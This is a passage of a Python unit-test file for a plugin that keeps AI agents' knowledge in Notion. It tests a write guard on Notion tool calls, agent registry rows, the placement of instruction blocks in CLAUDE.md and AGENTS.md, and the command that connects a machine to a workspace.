        ds = loaded[COMPANY]["databases"]["Tasks"]["data_source_id"]
        self.assertEqual(loaded[COMPANY]["bound_person"], "user://" + OWNER)  # the form a people property takes
        self.assertEqual(loaded[COMPANY]["owner_person"], "user://" + OWNER)
        allow = checks.check_tool_call("mcp__%s__notion-create-pages" % COMPANY, sent_input({"parent": {"data_source_id": ds}, "pages": [{"properties": task(Access=[COMPANY_GROUP])}]}),
                                       loaded, PACKS, {"agent_id": AGENT_OK})
        self.assertEqual(allow.outcome, "allow", allow.reason)
        deny = checks.check_tool_call("mcp__%s__notion-create-pages" % COMPANY, sent_input({"parent": {"data_source_id": ds}, "pages": [{"properties": task()}]}),
                                      loaded, PACKS, {"agent_id": "abr-ffffffff"})
        self.assertEqual(deny.outcome, "allow")  # an unregistered agent writes private: Access holds the bound user alone
        other_workspace = dict(me, workspace_id=checks.normalize_id(new_id("0b0b")))
        self.assertTrue(any("reaches workspace" in p for p in workspace.binding_problems(binding, PACKS, other_workspace)))

    def test_registry_rows_pass_the_guard(self):
        binding = company_binding()
        resolved = workspace.resolved_pack("company", binding["modules"], PACKS)
        props = workspace.registry_row(name="x", agent_id="abr-12345678", kind="Repository agent", person_id=OWNER, connection=COMPANY,
                                       resolved=resolved, company_group_id=COMPANY_GROUP, repository="https://github.com/example-org/repo")
        verdict = checks.check_page_write(COMPANY, "Agents registry", props, "", bindings(binding), PACKS, context={"agent_id": "abr-12345678"})
        self.assertEqual(verdict.outcome, "allow", verdict.reason)
        self.assertEqual(props["Person"], ["user://" + OWNER])  # the one form Notion takes
        self.assertEqual(props["Access"], ["space_permission_group-" + COMPANY_GROUP])
        # Packs 2.4.0: no Agent memory box, no Schedule, no Runs where, no Routine kind.
        for gone in ("Agent memory", "Schedule", "Runs where"):
            self.assertNotIn(gone, props)
        routine = dict(props, Kind="Routine")
        self.assertIn("closed-select", checks.check_page_write(COMPANY, "Agents registry", routine, "", bindings(binding), PACKS,
                                                               context={"agent_id": "abr-12345678"}).checks)
        personal = personal_binding()
        presolved = workspace.resolved_pack("personal", personal["modules"], PACKS)
        props = workspace.registry_row(name="x", agent_id="abr-12345678", kind="Repository agent", person_id=OWNER, connection=PERSONAL,
                                       resolved=presolved, repository="https://github.com/example-org/repo")
        self.assertNotIn("Highest level", props)
        self.assertEqual(checks.check_page_write(PERSONAL, "Agents registry", props, "", bindings(), PACKS).outcome, "allow")

    def test_a_registry_row_kept_with_its_scope(self):
        """agents_from_rows keeps Person, Workspaces and the entity relations; registry_row's update form sends only what setup owns
        (Name, Agent id, Kind, Repository, the relations) and Person and Workspaces merged; Enabled, May write, Highest level and Access
        are kept unless a flag names one (GBrain: "a re-run keeps the recorded answers; a flag changes one",
        https://github.com/garrytan/gbrain/blob/555ccfb/docs/guides/setup.md?plain=1#L40-L43)."""
        binding = company_binding()
        resolved = workspace.resolved_pack("company", binding["modules"], PACKS)
        relations = workspace.registry_relations(resolved)
        self.assertEqual(sorted(relations), ["Concepts", "Deals", "Organizations", "People", "Projects"])
        project = new_id("6e6e")
        row = {"Agent id": "abr-12345678", "Enabled": "__NO__", "May write": json.dumps(["Tasks", "Decisions"]), "Highest level": "shared",
               "Kind": "Repository agent", "Person": json.dumps(["user://" + OWNER]), "Workspaces": json.dumps([COMPANY]),
               "Projects": json.dumps(["https://app.notion.com/p/%s" % project.replace("-", "")])}
        entry = workspace.agents_from_rows([(new_id("ab02"), row)], relations)["abr-12345678"]
        self.assertEqual((entry["enabled"], entry["may_write"], entry["highest_level"]), (False, ["Tasks", "Decisions"], "shared"))
        self.assertEqual(entry["person"], ["user://" + OWNER])
        self.assertEqual(entry["workspaces"], [COMPANY])
        self.assertEqual(entry["entities"], {"Projects": [checks.normalize_id(project)]})
        update = workspace.registry_row(name="repo", agent_id="abr-12345678", kind="Repository agent", person_id=COLLEAGUE,
                                        connection="notion-colleague", resolved=resolved, repository="https://github.com/example-org/repo",
                                        entities=[], existing=entry)
        for kept in ("Enabled", "May write", "Highest level", "Access"):
            self.assertNotIn(kept, update)
        self.assertEqual(update["Person"], ["user://" + OWNER, "user://" + COLLEAGUE])  # a second person is added
        self.assertEqual(update["Workspaces"], [COMPANY, "notion-colleague"])
        self.assertEqual(update["Projects"], [])
        flagged = workspace.registry_row(name="repo", agent_id="abr-12345678", kind="Repository agent", person_id=OWNER, connection=COMPANY,
                                         resolved=resolved, highest_level="internal", existing=entry, relations=False)
        self.assertEqual(flagged["Highest level"], "internal")  # --highest-level changes that one property
        self.assertNotIn("Projects", flagged)  # relations=False: a run that started with no block sends none
        self.assertEqual(flagged["Person"], ["user://" + OWNER])


class TestRepositoryLines(unittest.TestCase):
    WEBSITE = {"database": "Projects", "title": "Website", "url": "https://app.notion.com/p/" + "a" * 32}

    def test_instruction_file(self):
        """The file follows Claude Code's loading (https://code.claude.com/docs/en/memory#agents-md), first match wins."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.assertEqual(workspace.instruction_file(root).name, "CLAUDE.md")  # created if absent
            (root / "AGENTS.md").write_text("# Agents\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root).name, "AGENTS.md")  # no CLAUDE.md
            (root / "CLAUDE.md").write_text("@AGENTS.md\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root).name, "AGENTS.md")  # the template's case
            (root / "CLAUDE.md").write_text("<!-- kept for tools that cannot read AGENTS.md -->\n\n@AGENTS.md\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root).name, "AGENTS.md")  # nothing of its own besides the import
            (root / "CLAUDE.md").write_text("# Project\nRules.\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root).name, "CLAUDE.md")
            (root / "AGENTS.md").write_text("# Agents\n%s\n## Knowledge\n%s\n" % (workspace.MARK_START, workspace.MARK_END), encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root).name, "AGENTS.md")  # the markers stay where they are

    def test_only_dot_claude_claude_md(self):
        """A repository whose only instruction file is .claude/CLAUDE.md gets no second one at its root."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".claude").mkdir()
            (root / ".claude" / "CLAUDE.md").write_text("# Project\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root), root / ".claude" / "CLAUDE.md")
            (root / "AGENTS.md").write_text("# Agents\n", encoding="utf-8")
            self.assertEqual(workspace.instruction_file(root), root / ".claude" / "CLAUDE.md")  # it counts: AGENTS.md is not read

    def test_a_symlinked_claude_md_is_written_through(self):
        """CLAUDE.md symlinked to AGENTS.md: the lines land in AGENTS.md and the link stays
        (https://code.claude.com/docs/en/memory#share-one-file-with-other-coding-tools); a link out of the repository is left."""
        with tempfile.TemporaryDirectory() as tmp, tempfile.TemporaryDirectory() as away:
            root = Path(tmp)
            (root / "AGENTS.md").write_text("# Agents\n", encoding="utf-8")
            os.symlink("AGENTS.md", str(root / "CLAUDE.md"))
            target = workspace.instruction_file(root)
            self.assertEqual(os.path.realpath(str(target)), os.path.realpath(str(root / "AGENTS.md")))
            self.assertIsNone(workspace.outside(root, target))
            workspace.write_text(root / "CLAUDE.md", "# Agents\nmore\n")  # write_text itself never replaces a link
            self.assertTrue((root / "CLAUDE.md").is_symlink())
            self.assertEqual((root / "AGENTS.md").read_text(encoding="utf-8"), "# Agents\nmore\n")
            (root / "CLAUDE.md").unlink()
            (Path(away) / "SHARED.md").write_text("# Shared\n", encoding="utf-8")
            os.symlink(str(Path(away) / "SHARED.md"), str(root / "CLAUDE.md"))
            self.assertIn("outside the repository", workspace.outside(root, workspace.instruction_file(root)))

    def test_agents_md_not_read_is_named(self):
        """The note names a CLAUDE.md or CLAUDE.local.md that stops Claude from reading the AGENTS.md holding the lines, with the
        documented fixes (https://code.claude.com/docs/en/memory#when-claude-code-reads-agents-md); the person's ~/.claude/CLAUDE.md
        does not count."""
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp) / "home"
            root = home / "work" / "repo"
            root.mkdir(parents=True)
            (home / ".claude").mkdir()
            (home / ".claude" / "CLAUDE.md").write_text("# mine\n", encoding="utf-8")
            agents = root / "AGENTS.md"
            agents.write_text("# Agents\n", encoding="utf-8")
            self.assertIsNone(workspace.unread_reason(root, agents, home=home))
            (root / "CLAUDE.local.md").write_text("# local\n", encoding="utf-8")
            reason = workspace.unread_reason(root, agents, home=home)
            self.assertIn("CLAUDE.local.md", reason)
            self.assertIn("@AGENTS.md", reason)
            self.assertIn("claude-md-and-agents-md", reason)
            (root / "CLAUDE.local.md").write_text("@AGENTS.md\n# local\n", encoding="utf-8")
            self.assertIsNone(workspace.unread_reason(root, agents, home=home))  # it imports it
            (root / "CLAUDE.local.md").unlink()
            (home / "work" / "CLAUDE.md").write_text("# parent\n", encoding="utf-8")
            self.assertIn(str(home / "work" / "CLAUDE.md"), workspace.unread_reason(root, agents, home=home))
            self.assertIsNone(workspace.unread_reason(root, root / "CLAUDE.md", home=home))

    def test_place_block(self):
        bullets = workspace.abrain_block("company", "abr-0123abcd", [self.WEBSITE])
        text, how = workspace.place_block("# Project\n\nSome rules.\n", bullets)
        self.assertIn("added a Knowledge section", how)
        self.assertIn(workspace.MARK_START + "\n" + workspace.FORMAT_COMMENT + "\n## Knowledge\n- Knowledge and memory", text)
        self.assertTrue(text.startswith("# Project\n\nSome rules.\n"))
        again, how = workspace.place_block(text, workspace.abrain_block("company", "abr-0123abcd"))
        self.assertIn("replaced", how)
        self.assertEqual((again.count(workspace.MARK_START), again.count(workspace.FORMAT_COMMENT), again.count("## Knowledge")), (1, 1, 1))
        self.assertIn("- Agent id abr-0123abcd.\n", again)
        self.assertNotIn("Agent memory", again)  # packs 2.4.0: the option is out of the model
        agent = session._AGENT_LINE.search(again)
        self.assertEqual(agent.group(1), "abr-0123abcd")
        self.assertIsNone(session._CONNECTION_LINE.search(again))  # no connection name is committed
        under, how = workspace.place_block("# X\n## Knowledge\n- an older line kept\n", bullets)
        self.assertIn("existing Knowledge heading", how)
        self.assertIn("- an older line kept", under)
        self.assertEqual(under.count("## Knowledge"), 1)
        self.assertIn(workspace.MARK_START + "\n" + workspace.FORMAT_COMMENT + "\n- Knowledge", under)
        old = workspace.MARK_START + "\n## Knowledge\n- line one\n- Agent id abr-00000000. Agent memory: on.\n\n# After\n"
        replaced, _ = workspace.place_block(old, bullets)
        self.assertNotIn("line one", replaced)
        self.assertIn("# After", replaced)

    def test_the_lines_of_format_2(self):
        """The context sentence only with entities, an entity line with or without its wiki, the side without a connection
        name; with no agent id (a folder with no origin), no id line and the context sentence says the repository's."""
        wiki = "https://app.notion.com/p/" + "c" * 32
        client = {"database": "Organizations", "title": "Marlow Bakery", "url": "https://app.notion.com/p/" + "b" * 32, "wiki": wiki}
        bullets = workspace.abrain_block("company", "abr-0123abcd", [client, self.WEBSITE])
        self.assertEqual(bullets, [
            "- Knowledge and memory live in Notion; the abrain plugin carries the map, the skills and the write guard.",
            "- This repository belongs to the company workspace; the abrain start text names this machine's connection to it.",
            "- Agent id abr-0123abcd.",
            "- This agent's context starts at the entity pages below: each holds its entity's compiled truth, and its timeline, decisions "
            "and facts are rows that link to it.",
            "- Entity page (Organizations): Marlow Bakery, https://app.notion.com/p/%s · wiki %s" % ("b" * 32, wiki),
            "- Entity page (Projects): Website, https://app.notion.com/p/%s" % ("a" * 32),
            "- Its tasks are that project's backlog, each linking its GitHub issue.",
            "- Code, skills and scripts live here; knowledge goes to Notion, not to files in this repository.",
        ])
        bare = workspace.abrain_block("personal")
        self.assertFalse(any("Agent id" in b or "context starts" in b for b in bare))
        self.assertIn("- This repository belongs to the personal workspace; the abrain start text names this machine's connection to it.", bare)
        mine = workspace.abrain_block("personal", None, [{"database": "Dossiers", "title": "Taxes", "url": "https://app.notion.com/p/" + "d" * 32}])
        self.assertIn("- This repository's context starts at the entity pages below: each holds its entity's compiled truth, and its "
                      "timeline, decisions and facts are rows that link to it.", mine)
        text, _how = workspace.place_block("", bullets)
        self.assertEqual(workspace.entities_in_lines(text), [dict(client, side="company"), dict(self.WEBSITE, side="company", wiki=None)])

    def test_entities_of_both_workspaces(self):
        """An agent may be tied to entities of both workspaces, one line each; an entity of the other workspace names its
        side in the line, so a re-run keeps it with its side (People and Organizations exist in both packs)."""
        person = {"database": "People", "title": "Ines", "url": "https://app.notion.com/p/" + "e" * 32, "side": "personal"}
        bullets = workspace.abrain_block("company", "abr-0123abcd", [dict(self.WEBSITE, side="company"), person])
        self.assertIn("- Entity page (People, personal workspace): Ines, https://app.notion.com/p/%s" % ("e" * 32), bullets)
        self.assertIn("- Entity page (Projects): Website, https://app.notion.com/p/%s" % ("a" * 32), bullets)
        text, _how = workspace.place_block("", bullets)
        self.assertEqual([(e["database"], e["side"]) for e in workspace.entities_in_lines(text)], [("Projects", "company"), ("People", "personal")])

    def test_a_format_1_block_becomes_format_2_in_place(self):
        """A block in format 1, with its connection name, is rewritten in place, one block, its entities kept (the
        older « (connection X) » is still read)."""
        old = ("# Repo\n\n%s\n## Knowledge\n- Knowledge and memory live in Notion; the abrain plugin carries the map, the skills and the "
               "write guard.\n- This repository belongs to the company workspace (connection %s).\n- Entity page (Projects): Website, "
               "https://app.notion.com/p/%s\n- Code, skills and scripts live here; knowledge goes to Notion, not to files in this "
               "repository.\n- Agent id abr-0123abcd.\n%s\n\n## Rules\nKept.\n") % (workspace.MARK_START, COMPANY, "a" * 32, workspace.MARK_END)
        kept = workspace.entities_in_lines(old)
        self.assertEqual(kept, [dict(self.WEBSITE, side="company", wiki=None)])
        new, how = workspace.place_block(old, workspace.abrain_block("company", "abr-0123abcd", kept))
        self.assertIn("replaced", how)
        self.assertEqual(new.count(workspace.MARK_START), 1)
        self.assertIn(workspace.FORMAT_COMMENT, new)
        self.assertNotIn("(connection", new)
        self.assertTrue(new.startswith("# Repo\n\n") and new.endswith("## Rules\nKept.\n"))

    def test_damaged_markers_are_left_alone(self):
        """GBrain's rule, "a hand-edited block with damaged markers is left alone and reported"
        (https://github.com/garrytan/gbrain/blob/555ccfb/docs/guides/setup.md?plain=1#L337-L338): an end marker with no start, two
        starts, or a start without its end whose lines are not abrain's (no Agent id line)."""
        bullets = workspace.abrain_block("company", "abr-0123abcd")
        for text in ("# R\n- a rule\n%s\n" % workspace.MARK_END,
                     "%s\n- one\n%s\n%s\n- two\n%s\n" % (workspace.MARK_START, workspace.MARK_END, workspace.MARK_START, workspace.MARK_END),
                     "%s\n## Knowledge\n- the person's own rule\n\n# After\n" % workspace.MARK_START):
            with self.subTest(text=text[:30]):
                new, how = workspace.place_block(text, bullets)
                self.assertEqual(new, text)
                self.assertTrue(how.startswith(workspace.DAMAGED), how)
                self.assertEqual(workspace.block_state(text)[0], "damaged")
        self.assertEqual(workspace.block_state("# R\n")[0], "none")
        self.assertEqual(workspace.block_state(workspace.place_block("", bullets)[0])[0], "whole")

    def test_repository_settings(self):
        """One write of .claude/settings.json, every other key kept: automatic memory off in
        every repository, and abrain enabled when its marketplace's name is known."""
        text, changed = workspace.repository_settings('{"permissions": {"allow": []}}')
        self.assertEqual(changed, ["autoMemoryEnabled"])
        self.assertEqual(json.loads(text), {"permissions": {"allow": []}, "autoMemoryEnabled": False})
        self.assertEqual(workspace.repository_settings(text), (text, []))
        self.assertEqual(json.loads(workspace.repository_settings(None)[0]), {"autoMemoryEnabled": False})
        both, changed = workspace.repository_settings('{"enabledPlugins": {"other@team-tools": false}}', "abrain@team-tools")
        self.assertEqual(changed, ["autoMemoryEnabled", "enabledPlugins"])
        self.assertEqual(json.loads(both), {"enabledPlugins": {"other@team-tools": False, "abrain@team-tools": True}, "autoMemoryEnabled": False})
        self.assertEqual(workspace.repository_settings(both, "abrain@team-tools")[1], [])
        self.assertEqual(workspace.plugin_name(), "abrain")
        for broken in ("{not json", "[1]", '{"enabledPlugins": ["abrain"]}'):
            with self.subTest(broken), self.assertRaises(ValueError):
                workspace.repository_settings(broken, "abrain@team-tools")


class TestOpenSelection(unittest.TestCase):
    def setUp(self):
        self.binding = company_binding()
        self.resolved = workspace.resolved_pack("company", self.binding["modules"], PACKS)
        self.target = [COMPANY_GROUP]

    def test_selection(self):
        n = lambda prefix: checks.normalize_id(new_id(prefix))  # noqa: E731  (ids as the parsers give them)
        mem_ok, mem_sensitive, mem_open, mem_other, mem_est = (n("0e01"), n("0e02"), n("0e03"), n("0e04"), n("0e05"))
        source = n("0f03")
        rows = {
            ARCHIVE: [(mem_ok, memory()), (mem_sensitive, memory(Sensitive="Health")), (mem_open, memory(Access=[COMPANY_GROUP])),
                         (mem_other, memory(Projects=[new_id("dead")])), (mem_est, memory())],
            "Sources": [(source, {"Title": "s", "Projects": [PROJECT], "Access": [OWNER], "Sensitive": "None"})],
        }
        widen, keep = workspace.open_selection(self.resolved, self.binding, rows, self.target, project_id=PROJECT,
                                               estimates={mem_est: {"level": "private"}})
        widened = {w["page_id"] for w in widen}
        self.assertEqual(widened, {mem_ok})
        reasons = {k["page_id"]: k["reason"] for k in keep}
        self.assertIn("Sensitive Health", reasons[mem_sensitive])
        self.assertIn("not private", reasons[mem_open])
        self.assertIn("not linked", reasons[mem_other])
        self.assertIn("estimated it private", reasons[mem_est])
        self.assertIn("narrowest Access", reasons[source])
        widen, keep = workspace.open_selection(self.resolved, self.binding, rows, self.target, project_id=PROJECT, excepted=[mem_ok[:8]])
        self.assertNotIn(mem_ok, {w["page_id"] for w in widen})


    def test_a_row_that_cites_a_sensitive_record_stays_closed(self):
        n = lambda prefix: checks.normalize_id(new_id(prefix))  # noqa: E731
        pay, plain, cites, clean = n("0f11"), n("0f12"), n("0e11"), n("0e12")
        row = {"Title": "x", "Projects": [PROJECT], "Access": [OWNER], "Sensitive": "None"}
        rows = {"Timeline / Evidence": [(cites, dict(row, **{"Evidence sources": [plain, pay]})), (clean, dict(row, **{"Evidence sources": [plain]}))],
                "Sources": [(pay, dict(row, Title="Unpaid invoices", Sensitive="Money and legal")), (plain, dict(row, Title="A mail"))]}
        widen, keep = workspace.open_selection(self.resolved, self.binding, rows, self.target, project_id=PROJECT)
        self.assertEqual([w["page_id"] for w in widen], [clean])
        self.assertIn("it cites « Unpaid invoices », marked Sensitive", {k["page_id"]: k["reason"] for k in keep}[cites])


class TestArguments(unittest.TestCase):
    def test_parse_and_applies(self):
        opts, errors = runs.parse_args("build-workspace", '--pack company --connection notion-x --parent abc --perimeter "one sentence, here"')
        self.assertEqual(errors, [])
        self.assertEqual(opts["perimeter"], "one sentence, here")
        self.assertTrue(runs.parse_args("build-workspace", "--pack nope")[1])
        self.assertTrue(runs.applies("build-workspace", "--pack company --connection x --parent p"))
        self.assertFalse(runs.applies("build-workspace", "--pack company --connection x --dry-run"))
        self.assertFalse(runs.applies("add-entity-type", "Vendors"))
        self.assertTrue(runs.applies("add-entity-type", "Vendors --apply"))
        self.assertFalse(runs.applies("open", "Website"))
        self.assertFalse(runs.applies("doctor", ""))
        self.assertTrue(runs.applies("module", "crm on"))
        self.assertIn("unknown argument --x", runs.parse_args("connect", "--x 1")[1][0])
        self.assertTrue(runs.parse_args("module", "crm maybe")[1])
        self.assertTrue(runs.parse_args("open", "")[1])
        self.assertIn("unknown argument --agent-memory", runs.parse_args("setup", "--agent-memory on")[1][0])  # packs 2.4.0
        opts, errors = runs.parse_args("setup", '--entity Website --entity "Marlow Bakery" --entity=https://app.notion.com/p/%s' % ("b" * 32))
        self.assertEqual((errors, opts["entity"]), ([], ["Website", "Marlow Bakery", "https://app.notion.com/p/" + "b" * 32]))
        self.assertIn("unknown argument --project", runs.parse_args("setup", "--project Website")[1][0])


# ---------------------------------------------------------------------------------------------
# The commands, through their hook

class TestConnect(CommandCase):
    def run_connect(self, args="", **row):
        settings = settings_for(self.company)
        self.view = new_id("7d7d")
        settings["databases"][ARCHIVE]["view_ids"] = [checks.normalize_id(self.view)]
        page = self.settings_page_id = new_id("5e5e")
        out = [self.typed("connect", args)]
        out.append(self.tool(COMPANY, "notion-get-self", {}, json.dumps(
            {"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "name": "Owner", "type": "person"}})))
        out.append(self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                            "tool_input": {"id": page}, "tool_response": settings_page(settings, page)}))
        registry = self.company["databases"]["Agents registry"]["data_source_id"]
        out.append(self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % registry}},
                             json.dumps({"results": [{"url": "https://app.notion.com/p/%s" % new_id("7a7a").replace("-", ""),
                                                      "Agent id": AGENT_OK, "Enabled": "__YES__", "May write": [ARCHIVE, "Tasks"],
                                                      "Highest level": "internal", "Kind": "Repository agent", **row}], "has_more": False})))
        return out

    def test_connect_writes_the_binding(self):
        out = self.run_connect("--connection %s" % COMPANY)
        self.assertIn("binds %s" % COMPANY, out[0])
        self.assertIn("Still to read", out[1])
        self.assertIn("written to", out[3])
        loaded, errors = session.load_bindings(self.binding_dir)
        self.assertEqual(errors, {})
        binding = loaded[COMPANY]
        self.assertEqual(binding["connection"], COMPANY)
        self.assertEqual(binding["bound_user_id"], checks.normalize_id(OWNER))
        self.assertEqual(binding["perimeter"], PERIMETER)
        self.assertEqual(binding["agents"][AGENT_OK]["may_write"], [ARCHIVE, "Tasks"])
        self.assertEqual(binding["pages"]["settings"]["page_id"], checks.normalize_id(self.settings_page_id))
        # The binding's new keys: ids only, a database's views among them.
        self.assertEqual(binding["databases"][ARCHIVE]["view_ids"], [checks.normalize_id(self.view)])
        self.assertEqual(sorted(binding["databases"]["Tasks"]), ["data_source_id", "database_id", "icon"])  # the pack's icon
        self.assertEqual(binding["databases"]["Tasks"]["icon"], "✅")
        self.assertNotIn("notion_url_prefixes", binding)
        self.assertEqual(session._classify(binding, None, checks.normalize_id(self.view)), (ARCHIVE, True))
        self.assertEqual(checks._target_in_binding(binding, checks.normalize_id(self.view)), (None, None))  # never a parent

    def test_a_registry_of_more_than_a_hundred_agents_is_read_whole(self):
        """Rows mode stops at 100 rows with no cursor: the note gives the SQL pages, whose agents are added to the binding."""
        registry, database = self.company["databases"]["Agents registry"]["data_source_id"], self.company["databases"]["Agents registry"]["database_id"]
        schema = {"Name": {"type": "title"}, "Agent id": {"type": "rich_text"}, "Enabled": {"type": "checkbox"}, "May write": {"type": "multi_select"},
                  "Person": {"type": "people"}, "Projects": {"type": "relation"}}
        rows = {new_id("%04x" % (0x7000 + n)): {"data_source_id": registry, "database": "Agents registry", "database_id": database, "title": "Agent %d" % n, "properties": {
            "Name": "Agent %d" % n, "Agent id": "abr-%08x" % n, "Enabled": "__YES__", "May write": ["Tasks", "Documents"], "Person": [OWNER],
            "Projects": [new_id("9a9b")]}} for n in range(230)}
        notion = fake_notion_mcp.Notion({"schemas": {registry: {"name": "Agents registry", "database_id": database, "schema": schema}}, "rows": rows})
        self.run_connect("--connection %s" % COMPANY)
        self.typed("connect", "--connection %s" % COMPANY)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "name": "Owner", "type": "person"}}))
        self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                 "tool_input": {"id": self.settings_page_id}, "tool_response": settings_page(settings_for(self.company), self.settings_page_id)})
        asked, calls = {"mode": "rows", "data_source_url": "collection://%s" % registry, "limit": 100}, 0
        while asked:
            calls += 1
            note = self.tool(COMPANY, "notion-query-data-sources", {"data": asked}, notion.call("notion-query-data-sources", {"data": asked}))
            more = note.split("More rows are left", 1)[1] if "More rows are left" in note else ""
            asked = json.JSONDecoder().raw_decode(more[more.index("{"):])[0] if more else None
        self.assertEqual(calls, 4)  # one in rows mode, then the whole registry, three pages in SQL
        agents = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"]
        self.assertEqual(len(agents), 230)
        self.assertEqual(agents["abr-000000e5"]["may_write"], ["Tasks", "Documents"])
        self.assertTrue(all(a["enabled"] and a["person"] and a["entities"]["Projects"] for a in agents.values()))

    def test_connect_with_a_parent_binds_the_structure_naming_it_only(self):
        """A workspace may hold a second structure (a scratch one), and the
        settings page may sit in « Agents », beside the page --parent names, so the search covers the whole workspace and the page
        bound is the one whose settings name --parent as their parent page; one naming another page, or none, is not bound."""
        parent, elsewhere, page, other_page, blank = new_id("9f9f"), new_id("9e9e"), new_id("5e5e"), new_id("5e5f"), new_id("5e5d")
        out = self.typed("connect", "--connection %s --parent %s" % (COMPANY, parent))
        self.assertIn('notion-search for "abrain settings" with no page_url', out)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "type": "person"}}))
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings", "page_url": parent}, json.dumps({"results": []}))
        self.assertIn("narrowed to a page", out)
        hits = [{"id": p, "title": "abrain settings", "type": "page"} for p in (other_page, blank, page)]
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": hits}))
        self.assertIn("3 page(s) titled", out)
        other = settings_for(dict(self.company, parent_page_id=checks.normalize_id(elsewhere)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": other_page}, "tool_response": settings_page(other, other_page)})
        self.assertIn("it is not bound", out)
        self.assertIn("notion-fetch %s" % checks.normalize_id(blank), out)
        nameless = settings_for(self.company)
        nameless.pop("parent_page_id", None)
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": blank}, "tool_response": settings_page(nameless, blank)})
        self.assertIn("names no parent page", out)
        self.assertIn("notion-fetch %s" % checks.normalize_id(page), out)
        self.assertEqual(session.load_bindings(self.binding_dir)[0], {})
        here = settings_for(dict(self.company, parent_page_id=checks.normalize_id(parent)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": page}, "tool_response": settings_page(here, page)})
        self.assertIn("settings read from the page", out)

    def test_connect_says_when_a_settings_page_cannot_be_read(self):
        """With no note, the page stayed « still to read » at each answer after it."""
        parent, notes, page = new_id("9f9f"), new_id("5e5e"), new_id("5e5f")
        me = json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "type": "person"}})
        plain = fake_notion_mcp.row_text(notes, {"title": "abrain settings", "content": "Notes of mine"})
        self.typed("connect", "--connection %s" % COMPANY)
        self.tool(COMPANY, "notion-get-self", {}, me)
        out = self.tool(COMPANY, "notion-fetch", {"id": notes}, plain)
        for words in ('the page "abrain settings" (%s) holds no settings that can be read' % notes, "Its binding is not written", "Version history", "a person renames it"):
            self.assertIn(words, out)
        self.typed("connect", "--connection %s --parent %s" % (COMPANY, parent))  # beside the structure's own: the next one found
        self.tool(COMPANY, "notion-get-self", {}, me)
        self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": [{"id": p, "title": "abrain settings", "type": "page"} for p in (notes, page)]}))
        out = self.tool(COMPANY, "notion-fetch", {"id": notes}, plain)
        self.assertIn("Next: notion-fetch %s." % checks.normalize_id(page), out)
        here = settings_for(dict(self.company, parent_page_id=checks.normalize_id(parent)))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": page}, "tool_response": settings_page(here, page)})
        self.assertIn("settings read from the page", out)

    def test_connect_with_a_parent_and_no_settings_page_found_binds_nothing(self):
        parent = new_id("9f9f")
        self.typed("connect", "--connection %s --parent %s" % (COMPANY, parent))
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "type": "person"}}))
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": []}))
        self.assertIn("Next: notion-fetch %s (the parent page)" % parent, out)  # a search may miss the page; the one it sits on lists it
        out = self.tool(COMPANY, "notion-fetch", {"id": parent}, fake_notion_mcp.row_text(parent, {"title": "Home", "content": ""}))
        self.assertIn("no structure is bound", out)
        self.assertIn("That page holds no database of the pack", out)
        self.assertEqual(session.load_bindings(self.binding_dir)[0], {})

    def test_connect_without_a_parent_stops_on_two_structures(self):
        first, second = new_id("5e5e"), new_id("5e5f")
        self.typed("connect", "--connection %s" % COMPANY)
        self.tool(COMPANY, "notion-get-self", {}, json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"}, "user": {"id": OWNER, "type": "person"}}))
        hits = [{"id": p, "title": "abrain settings", "type": "page"} for p in (first, second)]
        out = self.tool(COMPANY, "notion-search", {"query": "abrain settings"}, json.dumps({"results": hits}))
        self.assertIn("2 structures", out)
        self.assertIn("--parent", out)
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": first}, "tool_response": settings_page(settings_for(self.company), first)})
        self.assertIn("it is not bound", out)
        self.assertEqual(session.load_bindings(self.binding_dir)[0], {})
        # A machine already bound keeps its structure: the settings page its binding names is read.
        self.write_binding(dict(self.company, pages=dict(self.company["pages"], settings={"page_id": checks.normalize_id(second)})))
        out = self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__notion-fetch" % COMPANY,
                                       "tool_input": {"id": second}, "tool_response": settings_page(settings_for(self.company), second)})
        self.assertIn("settings read from the page", out)

    def test_connect_keeps_the_entities_of_a_set_up_agent(self):
        """Issue #4: the binding's entry holds the pages the agent's row links, before and after a second connect."""
        project = new_id("6e6e")
